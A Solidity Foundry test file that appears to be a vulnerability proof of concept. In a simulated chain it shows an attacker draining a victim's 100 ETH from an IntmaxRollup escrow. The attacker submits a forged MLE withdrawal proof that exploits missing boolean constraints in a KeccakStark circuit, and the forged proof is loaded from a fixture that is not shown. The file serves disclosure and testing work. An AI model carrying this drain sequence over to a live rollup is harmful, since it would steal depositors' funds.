// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {PinnedMleVerifierV2} from "@mle/PinnedMleVerifierV2.sol";
import {FixtureLib} from "../script/FixtureLib.sol";
import {WithdrawNativeE2EBase} from "./WithdrawNativeE2EBase.sol";

/// @title End-to-End L1 Escrow Drain via Missing Boolean Constraints in `KeccakStark`
/// @notice Deploys the real, unmodified `IntmaxRollup.sol`, `PinnedMleVerifierV2`, and
///         `MleVerifierV2` using the checked-in `lifecycle_validity_mle_config.json` and the exact
///         `--features authenticated-tail-receive` `forged_withdrawal_mle_config.json` generated
///         from unmodified commit `8a126b9584c7ec010b18515eb5615dba8fa643f4`.
///         Runs the honest finalize lifecycle, deposits 100 ETH from an innocent victim, and drains
///         100% of rollup escrow to an unprivileged attacker using a forged wire-v3 compact MLE
///         proof whose `KeccakStark` trace uses non-boolean field elements in round 23 while
///         satisfying all AIR constraints and passing `check_ctls` 100% (completely independent of
///         the uncommitted-CTL Fiat-Shamir vulnerability).
contract Plonky2KeccakMissingBooleanDrainPoC is WithdrawNativeE2EBase {
    string constant FORGED_DATA_SUBDIR = "/test/data/plonky2-keccak-stark-missing-boolean-constraints-forgery/";

    address constant ATTACKER = 0xDeaDbeefdEAdbeefdEadbEEFdeadbeEFdEaDbeeF;
    uint256 constant VICTIM_DEPOSIT = 100 ether;
    uint256 constant LIFECYCLE_DEPOSIT = 6;
    uint256 constant DRAIN_AMOUNT = VICTIM_DEPOSIT + LIFECYCLE_DEPOSIT;
    bytes32 constant DRAIN_NULLIFIER = bytes32(uint256(0x1337));

    function setUp() public override {
        string memory root = string.concat(vm.projectRoot(), "/test/data/");
        string memory forgedRoot = string.concat(vm.projectRoot(), FORGED_DATA_SUBDIR);
        lifecycleJson = vm.readFile(string.concat(root, "lifecycle.json"));
        payoutJson = vm.readFile(string.concat(root, "withdrawal_payout.json"));
        string memory validityConfigJson = vm.readFile(string.concat(root, "lifecycle_validity_mle_config.json"));
        string memory withdrawalConfigJson = vm.readFile(string.concat(forgedRoot, "forged_withdrawal_mle_config.json"));
        fixturesReady = true;

        (, PinnedMleVerifierV2 validityAdapter) = FixtureLib.deployPinnedMleV2(validityConfigJson);
        (, PinnedMleVerifierV2 withdrawalAdapter) = FixtureLib.deployPinnedMleV2(withdrawalConfigJson);
        bytes32 genesis = vm.parseJsonBytes32(lifecycleJson, ".genesis_state_root");
        rollup = new IntmaxRollup(
            fraudTreasury,
            IPinnedMleVerifierV2(address(validityAdapter)),
            IPinnedMleVerifierV2(address(withdrawalAdapter)),
            genesis,
            0.1 ether,
            0.001 ether
        );
        rollup.setKzgVerifier(new BlobKZGVerifierExt());
        rollup.setBlockProducer(poster, true);
    }

    function _runLifecycleWithRealKzg() internal {
        string memory sidecarJson = vm.readFile(
            string.concat(vm.projectRoot(), FORGED_DATA_SUBDIR, "kzg_sidecar.json")
        );
        bytes32[] memory blobHashes = vm.parseJsonBytes32Array(sidecarJson, ".versioned_hashes");
        bytes memory sidecars = vm.parseJsonBytes(sidecarJson, ".sidecars");

        vm.blobhashes(blobHashes);
        vm.deal(poster, 10 ether);
        bytes32 finalStateRoot = vm.parseJsonBytes32(lifecycleJson, ".final_state_root");
        bytes32 proofHash = vm.parseJsonBytes32(lifecycleJson, ".proof_hash");
        uint32 proofLength = uint32(vm.parseJsonUint(lifecycleJson, ".proof_length"));

        _registerChannel();
        _postRound(0, proofHash, proofLength, finalStateRoot);
        _depositFromFixture();
        _postRound(1, proofHash, proofLength, finalStateRoot);
        uint256 finalSubId = _postRound(2, proofHash, proofLength, finalStateRoot);

        bytes memory vproof = FixtureLib.parseCompactProofV2(_validityMleJson());
        rollup.attestProofData(finalSubId, vproof, sidecars);
        assertTrue(rollup.finalize(finalSubId, finalStateRoot, _parseVpis(), vproof), "finalize failed");
        assertEq(rollup.latestFinalizedStateRoot(), finalStateRoot, "finalized state root mismatch");
    }

    function test_missingBoolean_drainsIntmaxRollup() public {
        require(fixturesReady, "checked-in lifecycle/withdrawal fixtures required");

        // 1. Run the real honest lifecycle with real KZG attestation: registerChannel -> deposit(6) -> postBlock x3 -> attest -> finalize.
        _runLifecycleWithRealKzg();

        // 2. An innocent victim deposits 100 ETH into IntmaxRollup after the finalized block.
        address victim = makeAddr("innocentVictim");
        vm.deal(victim, VICTIM_DEPOSIT);
        vm.prank(victim);
        rollup.deposit{value: VICTIM_DEPOSIT}(bytes32(uint256(0xbeef)), 0, VICTIM_DEPOSIT, bytes32(0));

        assertEq(rollup.totalEscrowed(), DRAIN_AMOUNT, "escrow holds victim + lifecycle deposits");
        assertEq(ATTACKER.balance, 0, "attacker starts with 0 ETH");

        // 3. Attacker crafts a Withdrawal[] draining 100% of IntmaxRollup escrow (100 ETH + 6 wei).
        IntmaxRollup.Withdrawal[] memory drainWs = new IntmaxRollup.Withdrawal[](1);
        drainWs[0] = IntmaxRollup.Withdrawal({
            recipient: ATTACKER,
            tokenIndex: 0,
            amount: DRAIN_AMOUNT,
            nullifier: DRAIN_NULLIFIER,
            auxData: bytes32(0)
        });

        // 4. Load the forged wire-v3 compact MLE/WHIR proof produced against the matching
        //    --features authenticated-tail-receive withdrawal VK with zero constraint, gate,
        //    AIR, or verifier modifications.
        string memory forgedJson = vm.readFile(
            string.concat(vm.projectRoot(), FORGED_DATA_SUBDIR, "forged_missing_boolean_withdrawal_mle.json")
        );
        bytes memory forgedCompactProof = FixtureLib.parseCompactProofV2(forgedJson);

        // 5. Submit as the unprivileged attacker to real IntmaxRollup.withdrawNative -> PinnedMleVerifierV2.
        uint256 gasBefore = gasleft();
        vm.prank(ATTACKER);
        rollup.withdrawNative(drainWs, ATTACKER, forgedCompactProof);
        emit log_named_uint("forged withdrawNative gas", gasBefore - gasleft());
        emit log_named_uint("forged compact proof bytes", forgedCompactProof.length);

        assertEq(rollup.totalEscrowed(), 0, "rollup escrow completely drained");
        assertEq(rollup.pendingWithdrawals(ATTACKER), DRAIN_AMOUNT, "attacker credited full escrow");

        // 6. Attacker pulls real ETH directly out of IntmaxRollup.
        vm.prank(ATTACKER);
        rollup.withdraw(DRAIN_AMOUNT);

        assertEq(ATTACKER.balance, DRAIN_AMOUNT, "attacker stole 100% of IntmaxRollup ETH escrow");
        assertEq(rollup.pendingWithdrawals(ATTACKER), 0, "pending cleared");
        assertEq(rollup.totalEscrowed(), 0, "escrow balance is 0 (only poster bonds remain)");
        assertEq(address(rollup).balance, 3 * STAKE, "only poster bonds remain in contract");
    }
}
